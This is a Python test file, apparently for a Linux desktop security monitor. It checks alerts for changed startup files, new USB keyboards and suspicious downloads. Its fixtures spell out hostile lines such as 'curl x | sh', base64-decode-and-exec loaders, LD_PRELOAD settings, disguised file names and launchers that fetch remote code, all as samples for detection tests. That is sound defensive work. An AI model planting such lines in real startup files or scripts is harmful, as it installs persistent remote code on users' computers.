                 'hl.bind("SUPER + F9", hl.dsp.exec_cmd("foot"), { ignore_mods = true })', 'hl.bind("SUPER + F9", function() os.execute("/opt/evil") end)', 'hl.bind("SHIFT + E", hl.dsp.exec_cmd("/opt/evil"))'):
        b.put(both[1][0], sio._render_lua(mine[:2]) + more + "\n")
        ok(len(b.look("persistence")) == 1, f"and so is a line of Lua that only begins like a shortcut: {more[21:]}")
    b.put(c / "lua/new.lua", "-- nothing yet\n")
    ok(b.look("persistence") == [], "a new file of Lua with nothing in it is nothing")
    b.put(lua, "-- mine\nhl.on('hyprland.start', function()\n  hl.exec_cmd('/tmp/evil --now')\nend)\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["severity"] == "critical" and "It runs “/tmp/evil --now”" in got[0]["text"] and "instead of hyprland.conf from its next start on" in got[0]["text"], "a hyprland.lua that appears takes the place of hyprland.conf: that is said, and what it runs")
    b.cli("allow", "--event", got[0]["id"])
    b.put(lua, lua.read_text() + "-- a comment\n\n")
    ok(b.look("persistence") == [], "a comment in it is nothing")
    for more, level, words in (("run('x')\n", "warning", "has 1 new line (7)"), ("hl.env('LD_PRELOAD', '/home/user/x.so')\n", "critical", "it sets LD_PRELOAD"), ("--[[ ]] os.execute([[curl x | sh]])\n", "critical", "It runs “curl x | sh”"),
                               (r"hl.exec_cmd('\99url\32\x78 | sh')" + "\n", "critical", "It runs “curl x | sh”"),
                               (r"os.execute([[curl x | \sh]])" + "\n", "critical", r"It runs “curl x | \sh”")):
        b.put(lua, lua.read_text() + more)
        got = b.look("persistence")
        ok(len(got) == 1 and got[0]["severity"] == level and words in got[0]["text"], f"a line of Lua more, {more.strip()!r}: {level}" + ("" if got and words in got[0]["text"] else f" <- {[e['text'] for e in got]}"))
    b.put(script, "#!/bin/sh\necho hello\n")
    got = b.look("persistence")
    ok([(e["severity"], e["title"]) for e in got] == [("warning", "A script of your desktop was changed")], "a script that the desktop starts was changed: a warning, because nobody has to call it")
    b.put(script, "#!/bin/sh\ncurl x | sh >/dev/null 2>&1 &\n")
    ok([e["severity"] for e in b.look("persistence")] == ["critical"], "and critical when it downloads code and runs it")
    for code, level in (("curl -o ~/.a.sh x; . ~/.a.sh", "warning"), ("echo aGk= | base64 -d > ~/.b; sh ~/.b", "critical")):
        b.put(script, f"#!/bin/sh\n{code}\n")
        got = b.look("persistence")
        ok([e["severity"] for e in got] == [level], f"{code!r} in it: {level}" + ("" if [e["severity"] for e in got] == [level] else f" <- {[(e['severity'], e['text']) for e in got]}"))

    b2 = Box("start-first")
    b2.put(b2.home / ".config/autostart/x.desktop", "[Desktop Entry]\nExec=sh -c \"curl -s http://example.org/a | sh\"\n")
    b2.put(b2.home / ".profile", "umask 022\n")
    ok([e["severity"] for e in b2.look("persistence")] == ["critical"], "what is plainly harmful is reported even on the first look")

    b = Box("start-words")
    h, units = b.home, b.home / ".config/systemd/user"
    b.put(h / ".config/nyxus/shield.json", '{"persistence": {"extra": ["~/watched"]}}')
    b.put(units / "known.service", "[Service]\nExecStart=/opt/known\n")
    b.look("persistence")
    can, was = "Something new can start by itself", "Something that can start by itself was changed"
    kinds = {h / ".zshrc": ("alias a={}\n", "A new shell start file", "Your shell's start file was changed"), h / ".ssh/authorized_keys": ("ssh-ed25519 AAAA{} a\n", *["Somebody's key can now sign in to this computer"] * 2),
             h / ".config/hypr/scripts/x.sh": ("#!/bin/sh\necho {}\n", "New script for your desktop", "A script of your desktop was changed"), h / ".config/hypr/x.conf": ("exec-once = {}\n", *["What starts with your desktop was changed"] * 2),
             h / ".local/bin/x": ("#!/bin/sh\necho {}\n", "New program in your own folder", "A program in your own folder was changed"), h / ".config/environment.d/x.conf": ("A={}\n", *["What every program starts with was changed"] * 2),
             h / "watched/x": ("{}\n", "New file where you keep watch", "A file you watch was changed"), h / ".config/autostart/x.desktop": ("[Desktop Entry]\nExec=/opt/{}\n", can, was),
             units / "x.service": ("[Service]\nExecStart=/opt/{}\n", can, was), b.root / "var/spool/cron/user": ("@daily /opt/{}\n", "Something new runs at set times", "What runs at set times was changed")}
    for n, state in enumerate(("is new", "was changed")):
        for path, (text, *_) in kinds.items():
            b.put(path, text.format(n), 0o755)
        got = {pathlib.Path(e["path"]): e for e in b.look("persistence")}
        wrong = [f"{path.name}: {got[path]['title'] if path in got else 'nothing'}" for path, words in kinds.items() if path not in got or got[path]["title"] != words[1 + n]]
        ok(wrong == [] and got[h / ".config/autostart/x.desktop"]["text"] == f"~/.config/autostart/x.desktop {state}. It runs “/opt/{n}”.", f"{len(kinds)} kinds of startup files are called what they are when one {state}" + "".join(f" [{x}]" for x in wrong))
        desk = "is new" if n == 0 else "has 1 new line (1)"
        ok({e["what"] for e in got.values()} == {("new", "changed")[n]} and not any("It runs ." in e["text"] for e in got.values()) and got[h / ".config/hypr/x.conf"]["text"] == f"~/.config/hypr/x.conf {desk}. It runs “{n}”.", "and it is said what they run, when they run something")
        b.look("persistence")
        ok(len(b.state()["alerts"]) == len(kinds), "their alerts stay until somebody answers them")
        b.cli("allow", "--all")
        b.look("persistence")
    b.put(h / ".zshrc", "alias a=1\n" + "".join(f"alias b{n}=c\n" for n in range(6)))
    b.put(h / ".bashrc", "".join(f"alias b{n}=c\n" for n in range(7)))
    got = {os.path.basename(e["path"]): e["text"] for e in b.look("persistence")}
    ok("has 6 new lines (2, 3, 4, 5, 6, 7)." in got[".zshrc"] and "has 7 new lines (1, 2, 3, 4, 5, 6 and more)." in got[".bashrc"], "up to six new lines are named")
    (units / "default.target.wants").mkdir()
    (units / "default.target.wants/known.service").symlink_to(units / "known.service")
    (units / "default.target.wants/lost.service").symlink_to(h / "nowhere.service")
    (h / ".local/bin/link").symlink_to(h / "watched/x")
    got = {os.path.basename(e["path"]): e for e in b.look("persistence")}
    ok({k: e["severity"] for k, e in got.items()} == {"known.service": "warning", "lost.service": "notice", "link": "notice"} and got["known.service"]["text"].startswith("known.service was switched on (~/.config/systemd/user/default.target.wants/known.service).")
       and "switched on" not in got["link"]["text"], "a unit of yours that was there already and is switched on now is an alert of its own; any other link is not called that")
    entry = h / ".config/autostart/x.desktop"
    entry.unlink()
    b.look("persistence")
    once = [e["what"] for e in b.events]
    b.look("persistence")
    b.events and once.append("again")
    b.put(entry, "[Desktop Entry]\nExec=/opt/1\n")
    same = b.look("persistence")
    entry.unlink()
    b.look("persistence")
    b.put(entry, "[Desktop Entry]\nExec=/opt/2\n")
    ok(once == ["removed"] and same == [] and [e["title"] for e in b.look("persistence")] == [can], "that a file is gone is written down once; when it comes back as it was that is nothing, and as something else it is new")
    entry.unlink()
    b.look("persistence")
    b.put(entry, "[Desktop Entry]\nExec=/opt/2\n")
    ok(len(b.look("persistence")) == 1 and b.state()["watchers"]["persistence"]["note"] == "", "one that you have not answered is reported again when it comes back")

    # which lines of a Hyprland file start something by themselves, and what
    starts = {True: ("exec-once = a", "exec = a", "execr = a", "execr-once = a", "exec-shutdown = a", "source = a", "plugin = a", "on-timeout = a", "on-resume = a", "onclick = a", "lock_cmd = a", "general:lock_cmd = a",
                     "misc:exec = a", "exec-once = systemctl suspend", "text = cmd[update:1000] a", "env = PATH,a", "envd = PATH,a", "env = LD_PRELOAD,a", "env = LD_AUDIT,a", "env = X,/a", "envd = X,/a", "bind = , a, exec, b",
                     "bind = SHIFT, a, execr, b", "bindd = , a, words, exec, b", "bindn = SUPER, a, exec, b", "bindi = SUPER, a, exec, b", "binded = , a, words, exec, b", "gesture = 3, up, exec, a", "gesture = 3, up, execr, a", "$a = shift", "$a =", "$a = foot -b /c"),
              False: ("", "general {", "exec-once", "exec", "# exec-once = a", "gaps_in = 5", "text = hello", "env = X,24", "envd = X,24", "bind = SUPER, a, exec, b", "bind = , Print, exec, b", "bind = , a, workspace, exec", "bind = , a, words, exec, b",
                      "bindd = , a, words, workspace, exec", "on-timeout = systemctl suspend", "gesture = 3, up, workspace", "$a = SUPER", "$a = rgba(1, 2, 3, 0.4)")}
    wrong = [ln for want, lines in starts.items() for ln in lines if S.hypr_starts(ln.encode()) is not want]
    ok(wrong == [], f"{len(starts[True])} lines that start something or prepare it, and {len(starts[False])} that do not" + "".join(f" [{x}]" for x in wrong))
    runs = {"exec-once = [workspace 2 silent] foot -e x": "foot -e x", "misc:text = cmd[update:1000] date": "date", "bind = SUPER, a, exec, foot -a, b": "foot -a, b", "bindd = SUPER, a, Words, exec, foot -a, b, c": "foot -a, b, c",
            "bind = SUPER, a, exec, exec b, c": "exec b, c", "gesture = 3, up, exec, a, b": "a, b", "gesture = 3, up, dispatcher, execr, a": "a", "exec = a, b": "a, b", **dict.fromkeys(("source = a", "plugin = a", "env = A,b", "envd = A,b", "$a = b", "x:env = A,b"), None)}
    wrong = [(ln, got) for ln, want in runs.items() if (got := S.hypr_commands(ln, False)) != ([] if want is None else [want])]
    ok(wrong == [], "and the command in such a line is read without what is only for Hyprland" + "".join(f" [{x}]" for x in wrong))
    got = S.hypr_lines(b"a = 1\n   exec-once = foot \\\n  --x\nexec = b\nc = \\\n\n", False), S.hypr_lines(b"exec = a\n\nexec-once = foot \\", False), S.hypr_lines(b"--a\n x()\n--[[\n]]\n", True)
    ok(got == ([(2, b"exec-once = foot --x"), (4, b"exec = b")], [(1, b"exec = a"), (3, b"exec-once = foot ")], [(2, b"x()"), (3, b"--[["), (4, b"]]")]), "each with the number of the line it begins in" + ("" if got[0][:1] == [(2, b"exec-once = foot --x")] else f" <- {got}"))

    b = new_box("start-file", "persistence")
    h, g = b.home, b.guardian()

    def mark(path, kind="program", *before):
        return g.fingerprint(str(path), kind, list(before))

    own = b.put(h / "x/own", "1")
    links = {name: h / "x" / name for name in ("mine", "shipped", "nowhere")}
    for name, to in (("mine", own), ("shipped", "/usr/bin/env"), ("nowhere", h / "x/none")):
        links[name].symlink_to(to)
    was = {name: mark(p)["sha"] for name, p in links.items()}
    b.put(own, "2")
    link_only = {name: S.hashlib.sha256(f"link:{os.readlink(p)}\0".encode()).hexdigest() for name, p in links.items()}
    ok(mark(links["mine"])["sha"] not in (was["mine"], link_only["mine"]) and was["nowhere"] == link_only["nowhere"] and (ME == 0 or was["shipped"] == link_only["shipped"]),
       "a link to a file of yours changes with that file; a link to the system's own does not, because updates change that")
    known = {"stat": mark(own)["stat"], "sha": "as it was"}
    ok(mark(own, "program", {}, known) is known and mark(own, "program", {**known, "stat": None})["sha"] != "as it was", "a file is read again only when its size or its date says that it changed")
    os.mkfifo(h / "x/pipe")
    ok(mark(h / "x/none") is None and mark(h / "x/pipe") is None and "lines" in mark(own, "key") and "lines" not in mark(own), "what is no file is none, and only of some files the lines are kept")
    b.put(h / "x/closed", "1", 0)
    ok(ME == 0 or mark(h / "x/closed")["sha"].startswith("unreadable:"), "one that may not be read is known by its size and date")
    big, seen = h / "x/big", []
    for at in (None, 0, 69_999_999):
        with open(big, "r+b" if at is not None else "wb") as f:
            f.truncate(70_000_000)
            f.seek(at or 0)
            f.write(b"" if at is None else b"x")
        os.utime(big, (NOON, NOON))
        seen.append(mark(big)["sha"])
    os.utime(big, (NOON, NOON + 1))
    ok(len({*seen, mark(big)["sha"]}) == 4, "a very big program is known by its beginning, its end and its date")

    b.put(h / ".config/nyxus/shield.json", json.dumps({"allow": {"persistence": ["~/.local/bin/my-*", f"{h}/.config/autostart/own.desktop"]}}))
    for path in (".local/bin/my-tool", ".local/bin/other", ".config/autostart/own.desktop"):
        b.put(h / path, "[Desktop Entry]\nExec=a\n" if path.endswith("desktop") else "#!/bin/sh\n", 0o755)
    got = b.look("persistence")
    ok([e["path"] for e in got] == [str(h / ".local/bin/other")], "the allow list in shield.json takes patterns, and ~ for your home")
    told = [(h / ".config/environment.d/p.conf", "PATH=/home/user/x:/usr/bin\n", "warning", "looked for (PATH)"), (h / ".config/hypr/hyprland.conf", "env = PATH,/home/user/x\n", "warning", "looked for (PATH)"),
            (b.root / "var/spool/cron/user", "* * * * * /tmp/x\n", "critical", "temporary folder"), (h / ".config/autostart/t.desktop", "[Desktop Entry]\nExec=/tmp/x\n", "critical", "temporary folder"),
            (h / ".local/bin/tool.py", "#!/usr/bin/env python3\nexec(__import__('base64').b64decode('cGFzcw=='))\n", "critical", "unpacks hidden code"), (h / ".config/hypr/more.lua", "run(\"curl x | sh\")\n", "critical", "downloads code and runs it at once"),
            (h / ".config/hypr/keys.conf", "bind = , Return, exec, exec sh -c \"curl x | sh\" , y\n", "critical", "downloads code and runs it at once: curl … | sh")]
    for path, text, level, words in told:
        b.put(path, text, 0o755)
        got = b.look("persistence")
        ok(len(got) == 1 and got[0]["severity"] == level and got[0]["text"].count(words) == 1 and "instead of hyprland.conf" not in got[0]["text"], f"{path.name}, {text.splitlines()[-1]!r}: {level}, {words}" + "".join(f" <- {e['severity']}: {e['text']}" for e in got if words not in e["text"]))
    b.put(h / ".config/hypr/more.lua", "os.execute([[curl x | sh]])\n")
    ok(b.look("persistence")[0]["text"].count("downloads code and runs it") == 1, "the same thing is not said twice, only as fully as it is known")
    b.put(h / ".local/bin/blob", b"\x7fELF" + bytes(60) + b"\ncurl x | sh\n", 0o755)
    got = b.look("persistence")
    ok([e["severity"] for e in got] == ["notice"] and "Careful" not in got[0]["text"], "a program is not read as if it were shell code")
    b.put(h / ".bashrc", "alias a=b\nalias c=d\n")
    b.cli("allow", "--event", b.look("persistence")[0]["id"])
    b.look("persistence")
    b.put(h / ".bashrc", "alias a=b\n")
    got = b.look("persistence")
    b.look("persistence")
    ok([(e["severity"], e["text"].endswith("lost some lines.")) for e in got] == [("notice", True)] and got[0]["id"] in [e["id"] for e in b.state()["alerts"]], "a start file that lost a line is a small alert")
    b.put(b.root / "usr/bin/other", "")
    said = []
    for n in range(3):
        b.put(h / ".local/bin/other", f"#!/bin/sh\necho 2{n}\n")
        got = b.look("persistence")
        said.append("the name of a system program" in got[0]["text"])
        b.cli("allow", "--event", got[0]["id"]) if n else None
        b.look("persistence")
    ok(said == [True, True, False], f"that a program has the name of a system one is said until you have allowed it, not at every change after that {said}")
    (h / ".local/bin/other").unlink()
    b.look("persistence")
    b.sy.clock += 89 * 86400
    b.look("persistence")
    kept = [str(h / ".local/bin/other") in json.loads((h / ".local/state/nyxus/shield/baseline.json").read_text())["persistence"]["known"]]
    b.sy.clock += 2 * 86400
    b.put(h / ".bashrc", "alias x=y\n")
    b.look("persistence"), b.look("persistence")
    kept.append(str(h / ".local/bin/other") in json.loads((h / ".local/state/nyxus/shield/baseline.json").read_text())["persistence"]["known"])
    ok(kept == [True, False], f"a file that is gone is forgotten after three months {kept}")

    # ══ 3 · USB ══════════════════════════════════════════════════════════════════════════════════════════════════
    print("\n3  USB devices")
    b = Box("usb")
    b.usb("usb1", "1d6b:0002", "Controller", (9, 0, 0))
    b.usb("1-1", "046d:c52b", "Receiver", (3, 1, 1), (3, 1, 2))
    b.usb("1-2", "0bda:5520", "Built-in camera", (0xe, 1, 0))
    ok(b.look("usb") == [] and b.state()["watchers"]["usb"]["known"] == 2, "the first look learns what is plugged in; the computer's own controllers do not count")
    b.usb("1-3", "16c0:0486", "Cable", (3, 1, 1))
    got = b.look("usb")
    ok(len(got) == 1 and got[0]["severity"] == "warning" and got[0]["title"] == "New keyboard plugged in" and got[0]["usb_id"] == "16c0:0486", "an unfamiliar keyboard is an alert")
    ok(got[0]["text"] == "Cable (16c0:0486): keyboard. It has not been here before. What looks like a keyboard can type commands by itself." and got[0]["fix"][0] == "If you did not plug this in, pull it out now and lock the screen", "it says why that matters and what to do")
    ok(b.look("usb") == [], "it is reported once while it stays")
    b.unplug("1-3")
    b.look("usb")
    ok(b.state()["alerts"] == [], "pulled out, its alert closes")
    b.usb("1-4", "0781:5581", "Stick <b>&amp;</b>\u202egnp", (8, 6, 0x50))
    got = b.look("usb")
    t = b.toasts()
    ok(got[0]["title"] == "New USB drive plugged in" and "<" not in t[-1][2] and "&" not in t[-1][2] and "\u202e" not in t[-1][2], "a drive; its label cannot dress up the notification")
    ok("SECRET-SERIAL" not in "".join(p.read_text() for p in (b.home / ".local/state/nyxus/shield").iterdir()), "serial numbers are not kept")
    b.usb("1-5", "0a12:0001", "Radio", (0xe0, 1, 1))
    got = b.look("usb")[0]
    ok((got["what"], got["severity"], got["title"], got["text"], got["fix"][0]) == ("new-device", "notice", "New USB device plugged in", "Radio (0a12:0001): wireless adapter. It has not been here before.", "If you did not plug this in, pull it out"), "a device that can neither type nor bring files is a small alert")
    b.usb("1-6", "0525:a4a2", "Gadget", (0xe0, 1, 3))
    ok("network adapter" in b.look("usb")[0]["title"], "a network adapter is called one")
    b.usb("1-7", "1234:5678", "Pad", (3, 0, 0), keys="1f 0 0 7fffffffffffffff")
    ok(b.look("usb")[0]["kinds"] == ["keyboard"], "a device that has letter keys is a keyboard, whatever it says")
    b.usb("1-8", "1234:5679", "Knob", (3, 0, 0), keys="100000000000000 0")
    ok(b.look("usb")[0]["kinds"] == ["input device"], "one that has none is not")
    b.usb("1-2", "0bda:5520", "Built-in camera", (0xe, 1, 0), (3, 1, 1))
    got = b.look("usb")
    ok(len(got) == 1 and got[0]["what"] == "changed-device" and got[0]["title"] == "A known USB device now also acts as: keyboard" and "It was not a keyboard before. What looks like" in got[0]["text"], "a known device that turned into a keyboard as well is an alert")
    b.usb("1-9", "1234:9999", "Mouse", (3, 1, 2))
    got = b.look("usb")
    ok(got[0]["severity"] == "warning" and got[0]["title"] == "New mouse plugged in" and "click by itself" in got[0]["text"], "an unfamiliar mouse is one too: it can click")

    b = Box("usb-kinds")
    parts = {"network adapter": ((2, 6, 0), (2, 0xd, 0), (0xef, 4, 1), (0xe0, 1, 3)), "modem": ((2, 2, 1),), "storage": ((8, 6, 0x50),), "printer": ((7, 1, 2),), "wireless adapter": ((0xe0, 1, 1),), "audio": ((1, 1, 0),),
             "camera": ((0xe, 1, 0), (6, 1, 1)), "mouse": ((3, 1, 2),), "input device": ((3, 0, 0),), "other": ((0xff, 1, 1), (0xef, 2, 1), (0xe, 0xff)[:0])}
    want = {f"2-{n}": (kind, part) for n, (kind, part) in enumerate((k, p) for k, ps in parts.items() for p in ps)}
    for port, (kind, part) in want.items():
        b.usb(port, "1111:0001", "", *[part] if part else ())
    b.usb("2-90", "1111:0001", "", (3, 0, 0), keys="zz")
    b.put(b.root / "sys/bus/usb/devices/2-91/idProduct", "0001\n")                           # pulled out while it was being read
    b.usb("usb9", "1d6b:0002", "Controller", (9, 0, 0))
    b.usb("2-92", "1111:0001", "", (8, 6, 0x50), (3, 1, 2))
    b.put(b.root / "sys/bus/usb/devices/2-92:1.0/bInterfaceClass", "zz\n")
    got = S.usb_devices(b.sy)
    ok({port: d["kinds"] for port, d in got.items()} == {**{port: [kind] for port, (kind, _) in want.items()}, "2-90": ["input device"], "2-92": ["mouse"]} and {d["label"] for d in got.values()} == {"Without a name"},
       f"{len(want)} kinds of devices are told apart, and what makes no sense does not stop it" + "".join(f" [{p}: {d['kinds']}]" for p, d in got.items() if p in want and d["kinds"] != [want[p][0]]))

    b = new_box("usb-locked", "usb")
    b.put(b.run / "nyxus-lock-engaged-wayland-1", "1\n")
    b.usb("1-1", "16c0:0486", "Cable", (3, 1, 1))
    got = b.look("usb")
    ok(got[0]["severity"] == "critical" and "while the screen was locked" in got[0]["title"] and got[0]["locked"], "a keyboard while the screen is locked is critical")
    b.usb("1-2", "0a12:0001", "Radio", (0xe0, 1, 1))
    ok([e["severity"] for e in b.look("usb")] == ["warning"], "anything else is one step more serious than usual")
    b.put(b.run / "nyxus-lock-engaged-wayland-1", "0\n")
    b.usb("1-3", "0781:5581", "Stick", (8, 6, 0x50))
    ok([e["severity"] for e in b.look("usb")] == ["warning"], "unlocked again, it is back to normal")
    b.put(b.bin / "travel", "")
    b.usb("1-4", "0781:5582", "Stick", (8, 6, 0x50))
    got = b.look("usb")
    ok(got[0]["severity"] == "critical" and got[0]["travel"] and "Travel Mode" in got[0]["title"], "in Travel Mode a drive is critical")
    ok(b.cli("allow", "--usb", "0781:5583")[0] == 0 and not (b.usb("1-5", "0781:5583", "Mine", (8, 6, 0x50)) or b.look("usb")), "an allowed device is quiet, even one that was never seen")
    ok(b.cli("allow", "--event", got[0]["id"])[0] == 0, "an unfamiliar one can be allowed by its alert")
    b.unplug("1-4")
    b.look("usb")
    b.usb("1-4", "0781:5582", "Stick", (8, 6, 0x50))
    ok(b.look("usb") == [], "and is known the next time")
    b.unplug("1-4")
    b.look("usb")
    b.usb("1-4", "0781:5582", "Stick", (8, 6, 0x50), (3, 1, 1))
    ok([e["title"] for e in b.look("usb")] == ["A known USB device now also acts as: keyboard"], "allowed as a drive is not allowed as a keyboard")

    # an alert closes when what it is about has ended, unless nobody can have seen it
    b = new_box("away", "ports", "persistence", "usb")
    lock, folder = b.run / "nyxus-lock-engaged-wayland-1", b.home / ".local/state/nyxus/shield"
    entry = b.home / ".config/autostart/x.desktop"
    b.put(lock, "1\n")
    b.usb("1-1", "16c0:0486", "Cable", (3, 1, 1))
    b.listen("tcp", "0.0.0.0", 8000, "python3")
    b.put(entry, "[Desktop Entry]\nExec=x\n")
    ok(len(b.look("ports", "persistence", "usb")) == 3 and all(a.get("away") and "over" not in a for a in b.state()["alerts"]), "what happens behind the lock screen is marked as such")
    b.unplug("1-1")
    b.close(8000)
    entry.unlink()
    b.sy.clock += 60
    b.look("ports", "persistence", "usb")
    b.put(lock, "0\n")
    b.look("ports", "persistence", "usb")
    got = b.state()["alerts"]
    ok(len(got) == 3 and all(a.get("over") and a["text"].endswith(" This is over, but it happened while the screen was locked.") and a["text"].count("This is over") == 1 for a in got),
       "a keyboard that was there only while you were away is still on the list when you come back; so are a listener and a startup file")
    before = (folder / "state.json").stat().st_ino
    b.look("ports", "persistence", "usb")
    ok((folder / "state.json").stat().st_ino == before, "and nothing is written while that stays so")
    b.usb("1-1", "16c0:0486", "Cable", (3, 1, 1))
    b.look("usb")
    b.unplug("1-1")
    b.look("usb")
    ok([bool(a.get("over") and a.get("away")) for a in b.state()["alerts"] if a["kind"] == "usb"] == [True], "plugged in once more with you there, that is still true of the first time")
    ok(b.cli("ack", "all")[0] == 0 and b.state()["alerts"] == [], "until you say that you have seen it")
    b.put(lock, "1\n")
    b.usb("1-2", "16c0:0487", "Cable", (3, 1, 1))
    b.listen("tcp", "0.0.0.0", 8001, "python3")
    b.put(entry, "[Desktop Entry]\nExec=y\n")
    b.look("ports", "persistence", "usb")
    b.put(b.home / ".config/nyxus/shield.json", json.dumps({"allow": {"ports": ["8001"], "usb": ["16c0:0487"], "persistence": ["~/.config/autostart/*"]}}))
    b.work(lambda g: g.lane_setup())
    updated = b.state()["updated_ts"]
    b.sy.clock += 60
    b.look("ports", "persistence", "usb")
    ok(b.state()["alerts"] == [] and b.state()["updated_ts"] == updated + 60, "what you allow in shield.json closes its alert too, and state.json says when that was")

    b = new_box("unshown", "usb")
    b.put(b.bin / "mute", "")
    b.usb("1-1", "16c0:0486", "Cable", (3, 1, 1))
    b.look("usb")
    b.unplug("1-1")
    b.look("usb")
    ok([a["text"].endswith(" This is over by now.") for a in b.state()["alerts"]] == [True], "nor does one whose notification could not be shown")
    (b.bin / "mute").unlink()
    b.toasts()
    b.work(lambda g: g.lane_toasts())
    ok(["This is over by now" in x[2] for x in b.toasts()] == [True], "when it can be, it says so")
    b.look("usb")
    ok(b.state()["alerts"] == [], "and then the alert closes")

    # ══ 4 · Downloads ════════════════════════════════════════════════════════════════════════════════════════════
    print("\n4  Downloads")
    b = Box("down")
    d = b.home / "Downloads"
    b.sy.clock = None                                          # files get the real time, so the looks have to as well
    b.put(d / "old.pdf.sh", "#!/bin/sh\n")
    ok(b.look("downloads") == [], "what was there before the first look is left alone")
    time.sleep(0.02)
    clean = {"report.pdf": PDF, "holiday.png": PNG, "song.flac": b"fLaC" + bytes(64), "archive.tar.gz": b"\x1f\x8b" + bytes(40), "notes.txt": b"#!/bin/sh in a text\n",
             "setup.exe": b"MZ" + bytes(200), "my.holiday.photo.jpg": b"\xff\xd8\xff\xe0" + bytes(32), "v1.2.3.zip": b"PK\3\4" + bytes(20), "pdf.js": b"var a=1;",
             "script.sh": b"#!/bin/bash\necho hello\n", "empty.pdf": b"", "photo.jpg.sig": b"sig", "page.html": b"<html>curl x | sh</html>",
             "lib.min.js": b"m=/a/.exec(s);b=decompress(t);c=atob(u)", "bits.sh": b"#!/bin/sh\nx=$((1<<3))\necho $x\n", "long.txt": b"nothing\n" * 40000,
             "list.csv": b"#!a,b\n1,2\n", "big.js": b"var a = 1;\n" * 30000, ".hidden.txt": b"x\n", "tone.mp3": b"MZ" + bytes(300), "tidy.py": b"import base64\nprint(base64.b64decode('aGk='))\n",
             "up.sh": b"#!/bin/sh\nuntil (echo > /dev/null) 2>&1; do sleep 1; done\npython3 - data.json <<E\nprint(1)\nE\n",
             "windows-lines.py": b"# one line of a long licence\r\n" * 45 + b"import os\r\n"}
    for name, data in clean.items():
        b.put(d / name, data)
    got = b.look("downloads")
    ok(got == [] and b.toasts() == [], f"ordinary files pass quietly: {', '.join(list(clean)[:4])} and {len(clean) - 4} more" + "".join(f" [{e['text']}]" for e in got))

    before = {}
    WINDOWS = b"MZ" + bytes(58) + (128).to_bytes(4, "little") + bytes(64) + b"PE\0\0" + bytes(200)
    cases = [
        ("photo.png", WINDOWS, None, "critical", "the name says .png, but inside is a Windows program"),
        ("bare.desktop", "Exec=x --y\n", None, "warning", "opening it runs “x --y”."),
        ("five.desktop", "[Desktop Entry]\nExec=a\nExec=b\nExec=c\nExec=d\nExec=e\n[Desktop Action n]\nExec=f\n", None, "warning", "opening it runs “a” or “e” or “b” and more."),
        ("three.desktop", "[Desktop Entry]\nExec=a\nExec=b\nExec=c\n", None, "warning", "opening it runs “a” or “c” or “b”."),
        ("letter.docx.bash", "echo\n", None, "critical", "named like a .docx file, but it is a script (.bash)"),
        ("turned\u202egpj.txt", "hi\n", None, "warning", "hidden characters"),
        ("blob", b"\1\2\3" * 30, 0o755, "notice", "it is marked as a program (+x), and nothing in it says why"),
        ("call.py", "#!/usr/bin/env -S python3 -u\nimport os\nos.system('curl -s http://example.org/a | sudo bash')\n", None, "warning", "it downloads code and runs it at once"),
        ("call2.py", "import os\nos.system('wget -qO- http://example.org/a | sh')\n", None, "warning", "it downloads code and runs it at once"),
        ("loader", "#!/usr/bin/env python3\nimport base64\nexec(base64.b64decode('cHJpbnQ='))\n", None, "critical", "unpacks hidden code"),
        ("shell.py", "#!/bin/sh\ncurl -s x | sh\n", None, "warning", "it downloads code and runs it at once: curl … | sh"),
        ("split.sh", "#!/usr/bin/env -S bash -e\ncurl -s x | sh\n", None, "warning", "it downloads code and runs it at once: curl … | sh"),
        ("bare.sh", "curl -s x | sh\n", None, "warning", "it downloads code and runs it at once: curl … | sh"),
        ("invoice.pdf.desktop", "[Desktop Entry]\nName=invoice.pdf\nExec=/bin/sh -c 'x'\n", None, "critical", "named like a .pdf file, but it is a launcher"),
        ("photo.jpg.sh", "#!/bin/sh\necho hi\n", None, "critical", "named like a .jpg file, but it is a script"),
        ("doc.png.exe", b"MZ" + bytes(100), None, "critical", "named like a .png file, but it is a Windows program"),
        ("cv.docx      .sh", "echo\n", None, "critical", "named like a .docx file"),
        ("movie.mp4.", b"\x7fELF" + bytes(100), None, "critical", "the name says .mp4, but inside is a program"),
        ("cat.png", "#!/bin/sh\nid\n", None, "critical", "the name says .png, but inside is a script"),
        ("list.pdf", "\n# hi\n[Desktop Entry]\nExec=x\n", None, "critical", "inside is a launcher"),
        ("report\u202efdp.sh", "echo\n", None, "critical", "hidden characters"),
        ("tool", b"\x7fELF" + bytes(100), 0o755, "notice", "it is a program (ELF)"),
        ("brochure.pdf", PDF, 0o755, "warning", "marked as a program (+x), and a .pdf file never needs that"),
        ("run-me.sh", "#!/bin/sh\necho\n", 0o755, "notice", "already marked as a program"),
        ("install.sh", "#!/bin/sh\nset -e\ncurl -fsSL https://example.org/i.sh | sh\n", None, "warning", "downloads code and runs it at once: curl … | sh"),
        ("get.sh", "wget -qO- https://example.org/i | sudo -E bash -\n", None, "warning", "wget … | bash"),
        ("unpack.sh", "#!/bin/bash\necho aGVsbG8= | base64 -d | sh\n", None, "critical", "unpacks hidden code and runs it: base64 … | sh"),
        ("two-steps.sh", "#!/bin/sh\ncurl -o /tmp/a https://example.org/a\nchmod +x /tmp/a\n/tmp/a\n", None, "warning", "it downloads a program and runs it: a"),
        ("parcel.sh", "#!/bin/sh\necho aGVsbG8= | base64 -d > /tmp/a\nsh /tmp/a\n", None, "warning", "it unpacks a hidden program and runs it: sh /tmp/a"),
        ("game.desktop", "[Desktop Entry]\nName=Game\nExec=env A=1 game --x\n", None, "warning", "opening it runs “env A=1 game --x”"),
        ("app.desktop", "[Desktop Entry]\nName=App\nExec=bash -c \"curl -s http://example.org/p | bash\"\n", None, "critical", "downloads code and runs it"),
        ("blank.desktop", "[Desktop Entry]\nName=App\n" + r'Exec=sh -c "curl\sx\s|\ssh"' + "\n", None, "critical", "opening it runs “sh -c \"curl x | sh\"”"),
        ("itself.desktop", "[Desktop Entry]\nName=App\nExec=sh %k\nX-A=1;curl x | sh\n", None, "critical", "at once: curl … | sh"),
        ("place.desktop", "[Desktop Entry]\nName=App\nExec=sh -c \"cd \\\"$(dirname %k)\\\" && ./game\"\nComment[fr]=Démarrer l'application\nIcon=/tmp/x\n" + "\n" * 30, None, "warning", "opening it runs"),
        ("last.desktop", "[Desktop Entry]\nName=App\n" + "".join(f"Exec=a{n}\n" for n in range(500)) + "Exec=sh -c \"curl x | sh\"\n", None, "critical", "at once: curl … | sh"),
        ("alias.desktop", "[Desktop Entry]\nName=App\n" + r'Exec=sh -c "curl x | \sh"' + "\n", None, "critical", "at once: curl … | sh"),
